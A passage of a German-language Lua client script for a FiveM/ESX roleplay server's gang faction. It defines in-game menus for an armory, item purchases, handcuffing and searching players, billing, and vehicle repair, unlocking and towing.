                            label = ('%s: <span style="color:green;">%s</span>'):format(component.label, _U('armory_owned'))
                        else
                            if v.components[i] > 0 then
                                label = ('%s: <span style="color:green;">%s</span>'):format(component.label, _U('armory_item', ESX.Math.GroupDigits(v.components[i])))
                            else
                                label = ('%s: <span style="color:green;">%s</span>'):format(component.label, _U('armory_free'))
                            end
                        end
    
                        table.insert(components, {
                            label = label,
                            componentLabel = component.label,
                            hash = component.hash,
                            name = component.name,
                            price = v.components[i],
                            hasComponent = hasComponent,
                            componentNum = i
                        })
                    end
                end
            end
    
            if hasWeapon and v.components then
                label = ('%s: <span style="color:green;">></span>'):format(weapon.label)
            elseif hasWeapon and not v.components then
                label = ('%s: <span style="color:green;">%s</span>'):format(weapon.label, _U('armory_owned'))
            else
                if v.price > 0 then
                    label = ('%s: <span style="color:green;">%s</span>'):format(weapon.label, _U('armory_item', ESX.Math.GroupDigits(v.price)))
                else
                    label = ('%s: <span style="color:green;">%s</span>'):format(weapon.label, _U('armory_free'))
                end
            end
    
            table.insert(elements, {
                label = label,
                weaponLabel = weapon.label,
                name = weapon.name,
                components = components,
                price = v.price,
                hasWeapon = hasWeapon
            })
        end
        ESX.UI.Menu.Open('default', GetCurrentResourceName(), 'armory_buy_weapons', {
            title    = _U('armory_weapontitle'),
            align    = 'top-left',
            elements = elements
        }, function(data, menu)
            if data.current.hasWeapon then
                if #data.current.components > 0 then
                    OpenWeaponComponentShop(data.current.components, data.current.name, menu)
                end
            else
                ESX.TriggerServerCallback('awanta_gangscriptweilwireskönnendupic:buy', function(bought)
                    if bought then
                        if data.current.price > 0 then
                            ESX.ShowNotification(_U('armory_bought', data.current.weaponLabel, ESX.Math.GroupDigits(data.current.price)))

                        end
                        ESX.TriggerServerCallback('awanta_gangscriptweilwireskönnendupic:addWeapon', function()
                        end, data.current.name, data.current.price)
                        menu.close()
                       
                        OpenBuyWeaponsMenu()
                    else
                        ESX.ShowNotification(_U('armory_money'))
                    end
                end, data.current.price, societyName)
            end
        end, function(data, menu)
            menu.close()
        end)
    end

    function OpenWeaponComponentShop(components, weaponName, parentShop)
        ESX.UI.Menu.Open('default', GetCurrentResourceName(), 'armory_buy_weapons_components', {
            title    = _U('armory_componenttitle'),
            align    = 'top-left',
            elements = components
        }, function(data, menu)
            if data.current.hasComponent then
                ESX.ShowNotification(_U('armory_hascomponent'))
            else
         
                ESX.TriggerServerCallback('awanta_gangscriptweilwireskönnendupic:buyComponent', function(bought)
                    if bought then
                        if data.current.price > 0 then
                            ESX.ShowNotification(_U('armory_bought', data.current.componentLabel, ESX.Math.GroupDigits(data.current.price)))
                        end
    
                        menu.close()
                        parentShop.close()
                
                        OpenBuyWeaponsMenu()
                    else
                        ESX.ShowNotification(_U('armory_money'))
                    end
                end, weaponName, 2, data.current.componentNum)
            end
        end, function(data, menu)
            menu.close()
        end)
    end
    function OpenBuyItemsMenu(station, societyName)
        local elements = {}
    
        for i=1, #Config.Gangs[station].AuthorizedItems, 1 do
            local item = Config.Gangs[station].AuthorizedItems[i]

            table.insert(elements, {
                label = ('%s: <span style="color:green;">%s</span>'):format("".. item.label .."", _U('armory_item', ESX.Math.GroupDigits(item.price))),
                value = item.name,
                price = item.price
            })
        end

        ESX.UI.Menu.Open('default', GetCurrentResourceName(), 'armory_buy_items', {
            title    = "Gegenstände kaufen",
            align    = 'top-left',
            elements = elements,
        }, function(data, menu)
            TriggerServerEvent('awanta_gangscriptweilwireskönnendupic:giveItem', data.current.value, data.current.price)
        end, function(data, menu)
            menu.close()
        end)
    end
    
    AddEventHandler('awanta_gangscriptweilwireskönnendupic:hasEnteredMarker', function(station, part, partNum)
    if part == 'Armory' then
        CurrentAction     = 'menu_armory'
        CurrentActionMsg  = _U('open_armory')
        CurrentActionData = {station = station}
    end

    if part == 'Lager' then
        CurrentAction     = 'lager'
        CurrentActionMsg  = 'Drücke ~input_pickup~ um das Lager zu verwalten'
        CurrentActionData = {station = station}
    end

    if part == 'Weapons' then
        CurrentAction     = 'weapons'
        CurrentActionMsg  = 'Drücke ~input_pickup~ um die Fraktionswaffe zu verwalten'
        CurrentActionData = {station = station}
    end

    if part == 'Eingang' then
        CurrentAction     = 'eingang'
        CurrentActionMsg  = 'Drücke ~input_pickup~ um das Lager zu betreten'
        CurrentActionData = {station = station}
    end

    if part == 'Kleiderschrank' then
        CurrentAction     = 'kleiderschrank'
        CurrentActionMsg  = 'Drücke ~input_pickup~ für die Fraktions Kleidung'
        CurrentActionData = {station = station}
    end

    if part == 'Ausgang' then
        CurrentAction     = 'ausgang'
        CurrentActionMsg  = 'Drücke ~input_pickup~ um das Lager zu verlassen'
        CurrentActionData = {station = station}
    end
    
    if part == 'VehicleSpawner' then
        CurrentAction     = 'menu_vehicle_spawner'
        CurrentActionMsg  = _U('vehicle_spawner')
        CurrentActionData = {station = station, part = part, partNum = partNum}
    end

    if part == 'HelicopterSpawner' then
        CurrentAction     = 'menu_heli_spawner'
        CurrentActionMsg  = _U('vehicle_spawner')
        CurrentActionData = {station = station, part = part, partNum = partNum}
    end
    
    if part == 'BossActions' then
        CurrentAction     = 'menu_boss_actions'
        CurrentActionMsg  = _U('open_bossmenu')
        CurrentActionData = {}
    end
    
    end)
    
    AddEventHandler('awanta_gangscriptweilwireskönnendupic:hasExitedMarker', function(station, part, partNum)

        if not isInShopMenu then
            ESX.UI.Menu.CloseAll()
        end
    
        CurrentAction = nil
    end)
    
    local canSearch = false 

    function OpenActionsMenu(societyName)
        ESX.UI.Menu.CloseAll()
        local elements = {}
        for k,v in pairs(Config.Gangs) do
            if PlayerData.job ~= nil and PlayerData.job.name == v.JobName then
                if v.EnableIdentity then
                    table.insert(elements, {label = _U('id_card'), value = 'identity_card'})
                end
            end
        end
        for k,v in pairs(Config.Gangs) do
            if PlayerData.job ~= nil and PlayerData.job.name == v.JobName then
                if v.EnableBodyInter then
                    table.insert(elements, {label = _U('search'), value = 'search'})
                    table.insert(elements, {label = _U('handcuff'), value = 'handcuff'})
                    table.insert(elements, {label = _U('drag'), value = 'drag'})
                end
            end
        end
        for k,v in pairs(Config.Gangs) do
            if PlayerData.job ~= nil and PlayerData.job.name == v.JobName then
                if v.EnablePersonVeh then
                    table.insert(elements, {label = _U('put_in_vehicle'), value = 'put_in_vehicle'})
                    table.insert(elements, {label = _U('out_the_vehicle'), value = 'out_the_vehicle'})
                end
            end
        end
        for k,v in pairs(Config.Gangs) do
            if PlayerData.job ~= nil and PlayerData.job.name == v.JobName then
                if v.EnableMechanic then
                    table.insert(elements, {label = 'Fahrzeug aufbrechen',         value = 'hijack_vehicle'})
                    table.insert(elements, {label = 'Fahrzeug reparieren',			value = 'fix_vehicle'})
                    table.insert(elements, {label = 'Fahrzeug waschen',         value = 'clean_vehicle'})
                    table.insert(elements, {label = 'Fahrzeug abschleppen',       value = 'del_vehicle'})
                    table.insert(elements, {label = 'Flatbed bedienen',       value = 'flatbed'})
                end
            end
        end
        for k,v in pairs(Config.Gangs) do
            if PlayerData.job ~= nil and PlayerData.job.name == v.JobName then
                if v.EnableBilling then
                    table.insert(elements, {label = ('Rechnung erstellen'), value = 'billing'})
                    table.insert(elements, {label = ('» Rechnungen einsehen'), value = 'unpaid_bills'})
                end
            end
        end
        for k,v in pairs(Config.Gangs) do
            if PlayerData.job ~= nil and PlayerData.job.name == v.JobName then
                if v.EnableImpound ~= nil then
                    if v.EnableImpound then
                        table.insert(elements, {label = ('» Fahrzeug Interaktionen'), value = 'car'})
                        table.insert(elements, {label = ('» Objekte Platzieren'), value = 'object'})
                    
                    end
                end
            end
        end
        for k,v in pairs(Config.Gangs) do
            if PlayerData.job ~= nil and PlayerData.job.name == v.JobName then
                if v.EnableGWD ~= nil then
                    if v.EnableGWD then
                        table.insert(elements, {label = ('» GWD Optionen'), value = 'gwd'})
                    
                    end
                end
            end
        end
        ESX.UI.Menu.Open('default', GetCurrentResourceName(), 'citizen_interaction', {
            title    = _U('citizen_interaction'),
            align    = 'top-left',
            elements = elements
        }, function(data2, menu2)

            local closestPlayer, closestDistance = ESX.Game.GetClosestPlayer()
                local action = data2.current.value
                
                if action == 'flatbed' then
                    TriggerEvent("awanta_gangscriptweilwireskönnendupic:tow", source)
                elseif action == 'billing' then
                    ESX.UI.Menu.Open('dialog', GetCurrentResourceName(), 'customrechnung',{
                        title = "Grund"
                    },
                    function(data, menu)

                    local reason = tostring(data.value)

                    if reason == nil then
                            ESX.ShowNotification("Du musst einen Grund eingeben")
                    else
                        menu.close()

                        ESX.UI.Menu.Open(
                                'dialog', GetCurrentResourceName(), 'customrechnung2',
                                {
                                title = "Betrag"
                                },
                            function(data2, menu2)

                                local price = tonumber(data2.value)

                                if price == nil then
                                    ESX.ShowNotification("Du musst einen Betrag eingeben")
                                else
                                    menu2.close()
                                    local closestPlayer, closestDistance = ESX.Game.GetClosestPlayer()
                                    if closestPlayer == -1 or closestDistance > 4.0 then
                                        ESX.ShowNotification("~input_pickup~s ist niemand in der Nähe!")
                                    else
                                        TriggerServerEvent('esx_billing:sendBill',  GetPlayerServerId(closestPlayer), 'society_'.. ESX.GetPlayerData().job.name, reason, price)
                                    end
                                end

                            end, function(data2, menu2)
                                menu2.close()
                            end)
                    end

                    end, function(data2, menu2)
                    menu2.close()
                end)
                elseif action == 'identity_card' then
                    if closestPlayer ~= -1 and closestDistance <= 3.0 then
                        ESX.TriggerServerCallback('awanta_gangscriptweilwireskönnendupic:canSearch',function(canSearchPlayer)
                            if canSearchPlayer then
                                TriggerServerEvent('1283189237138173', GetPlayerServerId(closestPlayer), GetPlayerServerId(PlayerId()))
                                menu2.close()
                            else
                                TriggerEvent("furkan_notify", "#7e0000", "INFORMATION", "Du musst diese Person erst fesseln.", 5000, "frak", PlayerData.job.name)
                            end
                        end, GetPlayerServerId(closestPlayer))
                    else
                        TriggerEvent("furkan_notify", "#7e0000", "INFORMATION",_U('no_players_nearby'), 5000, "frak", PlayerData.job.name)
                    end
                elseif action == 'unpaid_bills' then
                    OpenUnpaidBillsMenu(closestPlayer)
                
                elseif action == 'search' then
                    if closestPlayer ~= -1 and closestDistance <= 3.0 then
                        local playerPed = GetPlayerPed(-1)
                        local _target = GetPlayerServerId(closestPlayer)
                        ESX.TriggerServerCallback('awanta_gangscriptweilwireskönnendupic:canSearch',function(canSearchPlayer)
                            if canSearchPlayer then
                                TriggerEvent('furkan_notify', "#7e0000", "INFORMATION", "Du durchsuchst die ID: " .._target, 5000, "frak", PlayerData.job.name)
                                TriggerServerEvent('awanta_gangscriptweilwireskönnendupic:message', GetPlayerServerId(closestPlayer), "Du wirst von der ID " .. GetPlayerServerId(PlayerId()) .. " durchsucht") 
                                TaskStartScenarioInPlace(playerPed, 'PROP_HUMAN_PARKING_METER', 0, true)
                                Citizen.Wait(6000)
                                ClearPedTasksImmediately(playerPed)
                                OpenBodySearchMenu(closestPlayer)
                            else
                                TriggerEvent("furkan_notify", "#7e0000", "INFORMATION", "Du musst diese Person erst fesseln.", 5000, "frak", PlayerData.job.name)
                            end
                        end, GetPlayerServerId(closestPlayer))
                    menu2.close()
                else
                    TriggerEvent("furkan_notify", "#7e0000", "INFORMATION",_U('no_players_nearby'), 5000, "frak", PlayerData.job.name)
                end
                elseif action == "car" then
                    openVehicleInteraction()
                elseif action == "object" then
                    openspawnobject()
                
                elseif action == 'handcuff' then

                    if closestPlayer ~= -1 and closestDistance <= 3.0 then
                        canSearch = not canSearch
            
                        TriggerServerEvent('awanta_gangscriptweilwireskönnendupic:handcuff', GetPlayerServerId(closestPlayer))
                    else
                        TriggerEvent("furkan_notify", "#7e0000", "INFORMATION",_U('no_players_nearby'), 5000, "frak", PlayerData.job.name)
                    end

                elseif action == 'drag' then
                    if closestPlayer ~= -1 and closestDistance <= 3.0 then
                    TriggerServerEvent('awanta_gangscriptweilwireskönnendupic:drag', GetPlayerServerId(closestPlayer))
                    else
                        TriggerEvent("furkan_notify", "#7e0000", "INFORMATION",_U('no_players_nearby'), 5000, "frak", PlayerData.job.name)
                    end
                elseif action == 'gwd' then
                        if closestPlayer ~= -1 and closestDistance <= 3.0 then
                            OpenGWD(GetPlayerServerId(closestPlayer))
                        else
                            TriggerEvent("furkan_notify", "#7e0000", "INFORMATION",_U('no_players_nearby'), 5000, "frak", PlayerData.job.name)
                        end
                elseif action == 'put_in_vehicle' then
                    if closestPlayer ~= -1 and closestDistance <= 3.0 then
                    TriggerServerEvent('awanta_gangscriptweilwireskönnendupic:putInVehicle', GetPlayerServerId(closestPlayer))
                    else
                        TriggerEvent("furkan_notify", "#7e0000", "INFORMATION",_U('no_players_nearby'), 5000, "frak", PlayerData.job.name)
                    end
                elseif action == 'out_the_vehicle' then
                    ESX.TriggerServerCallback('awanta_gangscriptweilwireskönnendupic:canSearch',function(canSearchPlayer)
                        if canSearchPlayer then
                            if closestPlayer ~= -1 and closestDistance <= 3.0 then
                            TriggerServerEvent('awanta_gangscriptweilwireskönnendupic:OutVehicle', GetPlayerServerId(closestPlayer))
                            else
                                TriggerEvent("furkan_notify", "#7e0000", "INFORMATION",_U('no_players_nearby'), 5000, "frak", PlayerData.job.name)
                            end
                        else
                            TriggerEvent("furkan_notify", "#7e0000", "INFORMATION", "Du musst diese Person erst fesseln.", 5000, "frak", PlayerData.job.name)
                        end
                    end, GetPlayerServerId(closestPlayer))
                elseif action == 'hijack_vehicle' then
                    local playerPed = PlayerPedId()
                    local vehicle = ESX.Game.GetVehicleInDirection()
                    local coords = GetEntityCoords(playerPed)
        
                    if IsPedSittingInAnyVehicle(playerPed) then
                        ESX.ShowNotification(_U('inside_vehicle'))
                        return
                    end
        
                    if DoesEntityExist(vehicle) then
                        isBusy = true
                        TaskStartScenarioInPlace(playerPed, 'WORLD_HUMAN_WELDING', 0, true)
                        Citizen.CreateThread(function()
                            Citizen.Wait(10000)
        
                            SetVehicleDoorsLocked(vehicle, 1)
                            SetVehicleDoorsLockedForAllPlayers(vehicle, false)
                            ClearPedTasksImmediately(playerPed)
                            ESX.ShowNotification(_U('vehicle_unlocked'))
                            isBusy = false
                        end)
                    else
                        ESX.ShowNotification(_U('no_vehicle_nearby'))
                    end
                elseif action == 'fix_vehicle' then
                    local playerPed = PlayerPedId()
                    local vehicle   = ESX.Game.GetVehicleInDirection()
                    local coords    = GetEntityCoords(playerPed)
        
                    if IsPedSittingInAnyVehicle(playerPed) then
                        ESX.ShowNotification(_U('inside_vehicle'))
                        return
                    end
        
                    if DoesEntityExist(vehicle) then
                        isBusy = true
                        TaskStartScenarioInPlace(playerPed, 'PROP_HUMAN_BUM_BIN', 0, true)
                        Citizen.CreateThread(function()
                            Citizen.Wait(20000)
        
                            SetVehicleFixed(vehicle)
                            SetVehicleDeformationFixed(vehicle)
                            SetVehicleUndriveable(vehicle, false)
                            SetVehicleEngineOn(vehicle, true, true)
                            ClearPedTasksImmediately(playerPed)
                            ESX.ShowNotification(_U('vehicle_repaired'))
                            isBusy = false
                        end)
                    else
                        ESX.ShowNotification(_U('no_vehicle_nearby'))
                    end
                elseif action == 'clean_vehicle' then
                    local playerPed = PlayerPedId()
                    local vehicle   = ESX.Game.GetVehicleInDirection()
                    local coords    = GetEntityCoords(playerPed)
        
                    if IsPedSittingInAnyVehicle(playerPed) then
                        ESX.ShowNotification(_U('inside_vehicle'))
                        return
                    end
        
                    if DoesEntityExist(vehicle) then
                        isBusy = true
                        TaskStartScenarioInPlace(playerPed, 'WORLD_HUMAN_MAID_CLEAN', 0, true)
                        Citizen.CreateThread(function()
                            Citizen.Wait(10000)
        
                            SetVehicleDirtLevel(vehicle, 0)
                            ClearPedTasksImmediately(playerPed)
                            ESX.ShowNotification(_U('vehicle_cleaned'))
                            isBusy = false
                        end)
                    else
                        ESX.ShowNotification(_U('no_vehicle_nearby'))
                    end
                elseif action == 'del_vehicle' then
                    local playerPed = PlayerPedId()
        
                    if IsPedSittingInAnyVehicle(playerPed) then
                        local vehicle = GetVehiclePedIsIn(playerPed, false)
        
                        if GetPedInVehicleSeat(vehicle, -1) == playerPed then
                            ESX.ShowNotification(_U('vehicle_impounded'))
                            ESX.Game.DeleteVehicle(vehicle)
                        else
                            ESX.ShowNotification(_U('must_seat_driver'))
                        end
                    else
                        local vehicle = ESX.Game.GetVehicleInDirection()
        
                        if DoesEntityExist(vehicle) then
                            ESX.ShowNotification(_U('vehicle_impounded'))
                            ESX.Game.DeleteVehicle(vehicle)
                        else
                            ESX.ShowNotification(_U('must_near'))
                        end
                    end
                elseif action == 'dep_vehicle' then
                    local playerPed = PlayerPedId()
                    local vehicle = GetVehiclePedIsIn(playerPed, true)
        
                    local towmodel = GetHashKey('flatbed')
                    local isVehicleTow = IsVehicleModel(vehicle, towmodel)
        
                    if isVehicleTow then
                        local targetVehicle = ESX.Game.GetVehicleInDirection()
        
                        if CurrentlyTowedVehicle == nil then
                            if targetVehicle ~= 0 then
                                if not IsPedInAnyVehicle(playerPed, true) then
                                    if vehicle ~= targetVehicle then
                                        AttachEntityToEntity(targetVehicle, vehicle, 20, -0.5, -5.0, 1.0, 0.0, 0.0, 0.0, false, false, false, false, 20, true)
                                        CurrentlyTowedVehicle = targetVehicle
                                        ESX.ShowNotification(_U('vehicle_success_attached'))
        
                                        if NPCOnJob then
                                            if NPCTargetTowable == targetVehicle then
                                                ESX.ShowNotification(_U('please_drop_off'))
                                                Config.Zones.VehicleDelivery.Type = 1
        
                                                if Blips['NPCTargetTowableZone'] then
                                                    RemoveBlip(Blips['NPCTargetTowableZone'])
                                                    Blips['NPCTargetTowableZone'] = nil
                                                end
        
                                                Blips['NPCDelivery'] = AddBlipForCoord(Config.Zones.VehicleDelivery.Pos.x, Config.Zones.VehicleDelivery.Pos.y, Config.Zones.VehicleDelivery.Pos.z)
                                                SetBlipRoute(Blips['NPCDelivery'], true)
                                            end
                                        end
                                    else
                                        ESX.ShowNotification(_U('cant_attach_own_tt'))
                                    end
                                end
                            else
                                ESX.ShowNotification(_U('no_veh_att'))
                            end
                        else
                            AttachEntityToEntity(CurrentlyTowedVehicle, vehicle, 20, -0.5, -12.0, 1.0, 0.0, 0.0, 0.0, false, false, false, false, 20, true)
                            DetachEntity(CurrentlyTowedVehicle, true, true)
        
                            if NPCOnJob then
                                if NPCTargetDeleterZone then
        
                                    if CurrentlyTowedVehicle == NPCTargetTowable then
                                        ESX.Game.DeleteVehicle(NPCTargetTowable)
                                        TriggerServerEvent('esx_mechanicjob:onNPCJobMissionCompleted')
                                        StopNPCJob()
                                        NPCTargetDeleterZone = false
                                    else
                                        ESX.ShowNotification(_U('not_right_veh'))
                                    end
        
                                else
                                    ESX.ShowNotification(_U('not_right_place'))
                                end
                            end
        
                            CurrentlyTowedVehicle = nil
                            ESX.ShowNotification(_U('veh_det_succ'))
                        end
                    else
                        ESX.ShowNotification(_U('imp_flatbed'))
                    end
                end
        end, function(data2, menu2)
            menu2.close()
        end)
    end
    
function OpenUnpaidBillsMenu(player)
local elements = {}

ESX.TriggerServerCallback('esx_billing:getTargetBills', function(bills)
for k,bill in ipairs(bills) do
    table.insert(elements, {
        label = ('%s - <span style="color:red;">%s</span>'):format(bill.label, _U('armory_item', ESX.Math.GroupDigits(bill.amount))),
        billId = bill.id
    })
end

ESX.UI.Menu.Open('default', GetCurrentResourceName(), 'billing', {
    title    = _U('unpaid_bills'),
    align    = 'top-left',
    elements = elements
}, nil, function(data, menu)
    menu.close()
end)
end, GetPlayerServerId(player))
end
    function OpenBodySearchMenu(player)
        TriggerEvent("340o9i53409jm53490:openPlayerInventory", GetPlayerServerId(player), GetPlayerName(player))
    end
    
    RegisterNetEvent('awanta_gangscriptweilwireskönnendupic:handcuff')
    AddEventHandler('awanta_gangscriptweilwireskönnendupic:handcuff', function()
        local playerPed = PlayerPedId()
        
        if not isHandcuffed then
            Wait(4000)
            RequestAnimDict('mp_arresting')
            while not HasAnimDictLoaded('mp_arresting') do
                Citizen.Wait(100)
            end
            isHandcuffed = true
            TaskPlayAnim(playerPed, 'mp_arresting', 'idle', 8.0, -8, -1, 49, 0, 0, 0, 0)
    
            SetEnableHandcuffs(playerPed, true)
            DisablePlayerFiring(playerPed, true)
            SetCurrentPedWeapon(playerPed, GetHashKey('WEAPON_UNARMED'), true) -- unarm player
            SetPedCanPlayGestureAnims(playerPed, false)
            FreezeEntityPosition(playerPed, true)
            DisplayRadar(false)
            
            if Config.EnableHandcuffTimer then
                if handcuffTimer.active then
                    ESX.ClearTimeout(handcuffTimer.task)
                end
    
                StartHandcuffTimer()
            end
        else
            Wait(5500)
            if Config.EnableHandcuffTimer and handcuffTimer.active then
                ESX.ClearTimeout(handcuffTimer.task)
            end
            isHandcuffed = false
            ClearPedSecondaryTask(playerPed)
            SetEnableHandcuffs(playerPed, false)
            DisablePlayerFiring(playerPed, false)
            SetPedCanPlayGestureAnims(playerPed, true)
            FreezeEntityPosition(playerPed, false)
            DisplayRadar(true)
        end
    end)
    
    AddEventHandler('playerSpawned', function(spawn)
        isDead = false
        TriggerEvent('awanta_gangscriptweilwireskönnendupic:unrestrain')
    
        if not hasAlreadyJoined then
            TriggerServerEvent('awanta_gangscriptweilwireskönnendupic:spawned')
        end
        hasAlreadyJoined = true
    end)

    
    RegisterNetEvent('awanta_gangscriptweilwireskönnendupic:unrestrain')
    AddEventHandler('awanta_gangscriptweilwireskönnendupic:unrestrain', function()
        if isHandcuffed then
            local playerPed = PlayerPedId()
            isHandcuffed = false
    
            ClearPedSecondaryTask(playerPed)
            SetEnableHandcuffs(playerPed, false)
            DisablePlayerFiring(playerPed, false)
            SetPedCanPlayGestureAnims(playerPed, true)
            FreezeEntityPosition(playerPed, false)
            DisplayRadar(true)
    
            -- end timer
            if Config.EnableHandcuffTimer and handcuffTimer.active then
                ESX.ClearTimeout(handcuffTimer.task)
            end
        end
    end)
    
    RegisterNetEvent('awanta_gangscriptweilwireskönnendupic:drag')
    AddEventHandler('awanta_gangscriptweilwireskönnendupic:drag', function(copId)
        if isHandcuffed then
            dragStatus.isDragged = not dragStatus.isDragged
            dragStatus.CopId = copId
        end
    end)
    
    Citizen.CreateThread(function()
        local wasDragged
    
        while true do
            local sleep = 2000
            local playerPed = PlayerPedId()
    
            if isHandcuffed and dragStatus.isDragged then
                sleep = 0
                local targetPed = GetPlayerPed(GetPlayerFromServerId(dragStatus.CopId))
    
                if DoesEntityExist(targetPed) and IsPedOnFoot(targetPed) and not IsPedDeadOrDying(targetPed, true) then
                    if not wasDragged then
                        AttachEntityToEntity(playerPed, targetPed, 11816, 0.54, 0.54, 0.0, 0.0, 0.0, 0.0, false, false, false, false, 2, true)
                        wasDragged = true
                    else
                        Citizen.Wait(1000)
                    end
                else
                    wasDragged = false
                    dragStatus.isDragged = false
                    DetachEntity(playerPed, true, false)
                end
            elseif wasDragged then
                wasDragged = false
                sleep = 0
                DetachEntity(playerPed, true, false)
            else
                Citizen.Wait(500)
            end
            Citizen.Wait(sleep)
        end
    end)
    
    RegisterNetEvent('awanta_gangscriptweilwireskönnendupic:putInVehicle')
    AddEventHandler('awanta_gangscriptweilwireskönnendupic:putInVehicle', function()
        if isHandcuffed then
            local playerPed = PlayerPedId()
            local coords = GetEntityCoords(playerPed)
    
            if IsAnyVehicleNearPoint(coords, 5.0) then
                local vehicle = GetClosestVehicle(coords, 5.0, 0, 71)
    
                if DoesEntityExist(vehicle) then
                    local maxSeats, freeSeat = GetVehicleMaxNumberOfPassengers(vehicle)
    
                    for i=maxSeats - 1, 0, -1 do
                        if IsVehicleSeatFree(vehicle, i) then
                            freeSeat = i
                            break
                        end
                    end
    
                    if freeSeat then
                        TaskWarpPedIntoVehicle(playerPed, vehicle, freeSeat)
                        dragStatus.isDragged = false
                    end
                end
            end
        end
    end)
    
    RegisterNetEvent('awanta_gangscriptweilwireskönnendupic:OutVehicle')
    AddEventHandler('awanta_gangscriptweilwireskönnendupic:OutVehicle', function()
        local playerPed = PlayerPedId()
    
        if IsPedSittingInAnyVehicle(playerPed) then
            local vehicle = GetVehiclePedIsIn(playerPed, false)
            TaskLeaveVehicle(playerPed, vehicle, 64)
        end
    end)
    
    -- Handcuff
    Citizen.CreateThread(function()
        while true do
            local sleep = 2000
        
            local playerPed = PlayerPedId()

            if isHandcuffed then
                sleep = 0
                DisableAllControlActions(0)
                EnableControlAction(0, 1, true) -- Disable pan
                EnableControlAction(0, 2, true) -- Disable tilt
                DisableControlAction(0, 24, true) -- Attack
                DisableControlAction(0, 257, true) -- Attack 2
                DisableControlAction(0, 25, true) -- Aim
                DisableControlAction(0, 263, true) -- Melee Attack 1
                DisableControlAction(0, 32, true) -- W
                DisableControlAction(0, 34, true) -- A
                DisableControlAction(0, 31, true) -- S
                DisableControlAction(0, 30, true) -- D
                EnableControlAction(0, 311, true) -- E
    
                DisableControlAction(0, 45, true) -- Reload
                DisableControlAction(0, 22, true) -- Jump
                DisableControlAction(0, 44, true) -- Cover
                DisableControlAction(0, 37, true) -- Select Weapon
                DisableControlAction(0, 23, true) -- Also 'enter'?
    
                DisableControlAction(0, 288,  true) -- Disable phone
                DisableControlAction(0, 289, true) -- Inventory
                DisableControlAction(0, 170, true) -- Animations
                DisableControlAction(0, 167, true) -- Job
    
                DisableControlAction(0, 0, true) -- Disable changing view
                DisableControlAction(0, 26, true) -- Disable looking behind
                DisableControlAction(0, 73, true) -- Disable clearing animation
                DisableControlAction(2, 199, true) -- Disable pause screen
    
                DisableControlAction(0, 59, true) -- Disable steering in vehicle
                DisableControlAction(0, 71, true) -- Disable driving forward in vehicle
                DisableControlAction(0, 72, true) -- Disable reversing in vehicle
    
                DisableControlAction(2, 36, true) -- Disable going stealth
    
                DisableControlAction(0, 47, true)  -- Disable weapon
                DisableControlAction(0, 264, true) -- Disable melee
                DisableControlAction(0, 257, true) -- Disable melee
                DisableControlAction(0, 140, true) -- Disable melee
                DisableControlAction(0, 141, true) -- Disable melee
                DisableControlAction(0, 142, true) -- Disable melee
                DisableControlAction(0, 143, true) -- Disable melee
                DisableControlAction(0, 75, true)  -- Disable exit vehicle
                DisableControlAction(27, 75, true) -- Disable exit vehicle
    
                if IsEntityPlayingAnim(playerPed, 'mp_arresting', 'idle', 3) ~= 1 then
                    ESX.Streaming.RequestAnimDict('mp_arresting', function()
                        TaskPlayAnim(playerPed, 'mp_arresting', 'idle', 8.0, -8, -1, 49, 0.0, false, false, false)
                    end)
                end
            else
                Citizen.Wait(500)
            end
            Citizen.Wait(sleep)
        end
    end)
    
    function tableHasKey(table,key)
        return table[key] ~= nil
    end
    

    Citizen.CreateThread(function()
        while true do
            local sleep = 0
            if isInShopMenu then
                DisableControlAction(0, 75, true)  -- Disable exit vehicle
                DisableControlAction(27, 75, true) -- Disable exit vehicle
            end
            if IsControlJustReleased(0, 167) and not isDead and not ESX.UI.Menu.IsOpen('default', GetCurrentResourceName(), 'police_actions') then
                for k,v in pairs(Config.Gangs) do
                    if PlayerData.job ~= nil and PlayerData.job.name == v.JobName then
                        if v.EnableF6Menu then
                            OpenActionsMenu()
                        end
                    end
                end
            end
            if currentTask.task then
                if IsControlJustReleased(0, 38) then
                    ESX.ShowNotification(_U('impound_canceled'))
                    ESX.ClearTimeout(currentTask.task)
                    ClearPedTasks(PlayerPedId())
        
                    isImpounding = false
                end
            end
            Citizen.Wait(sleep) 
        end
    end)

    function StartHandcuffTimer()
        if Config.EnableHandcuffTimer and handcuffTimer.active then
            ESX.ClearTimeout(handcuffTimer.task)
        end
    
        handcuffTimer.active = true
    
        handcuffTimer.task = ESX.SetTimeout(Config.HandcuffTimer * 60000, function()
            ESX.ShowNotification(_U('unrestrained_timer'))
            TriggerEvent('esx_policejob:unrestrain')
            handcuffTimer.active = false
        end)
    end
    
local spawnedVehicles = {}

function OpenHelicopterSpawnerMenu(type, station, part, partNum)
    local playerCoords = GetEntityCoords(PlayerPedId())
    ESX.UI.Menu.Open('default', GetCurrentResourceName(), 'vehicle', {
        title    = _U('garage_title'),
        align    = 'top-left',
        elements = {
            {label = _U('garage_storeditem'), action = 'garage'},
            {label = _U('garage_storeitem'), action = 'store_garage'},
            {label = _U('garage_buyitem'), action = 'buy_vehicle'}
    }}, function(data, menu)
        if data.current.action == 'buy_vehicle' then
            local shopElements = {}
            local shopCoords = Config.Gangs[station].Helicopters[partNum].InsideShop
            local authorizedHelicopter = Config.Gangs[station].Helicopters[partNum].AuthorizedHelicopter[type][PlayerData.job.grade_name]

            if authorizedHelicopter then
                if #authorizedHelicopter > 0 then
                    for k,vehicle in ipairs(authorizedHelicopter) do
                        if IsModelInCdimage(vehicle.model) then
                            local vehicleLabel = GetLabelText(GetDisplayNameFromVehicleModel(vehicle.model))

                            table.insert(shopElements, {
                                label = ('%s - <span style="color:green;">%s</span>'):format(vehicleLabel, _U('shop_item', ESX.Math.GroupDigits(Config.Autopreis))),
                                name  = vehicleLabel,
                                model = vehicle.model,
                                price = Config.Autopreis,
                                props = vehicle.props,
                                type  = type
                            })
                        end
                    end

                    if #shopElements > 0 then
                        OpenShopMenu(shopElements, playerCoords, shopCoords)
                    else
                        ESX.ShowNotification(_U('garage_notauthorized'))
                    end
                else
                    ESX.ShowNotification(_U('garage_notauthorized'))
                end
            else
                ESX.ShowNotification(_U('garage_notauthorized'))
            end
        elseif data.current.action == 'garage' then
            local garage = {}
            ESX.TriggerServerCallback('awanta_gangscriptweilwireskönnendupichund:retrieveBadfrakVehicles', function(jobVehicles)
                if #jobVehicles > 0 then
                    local allVehicleProps = {}
                    local headlights = {}
                    for k,v in ipairs(jobVehicles) do
                        local props = json.decode(v.vehicle)
                     
                        if IsModelInCdimage(props.model) then
                            local vehicleName = GetLabelText(GetDisplayNameFromVehicleModel(props.model))
                            local label = ('%s'):format(vehicleName)
                            if v.stored then
                                table.insert(garage, {
                                    label = label,
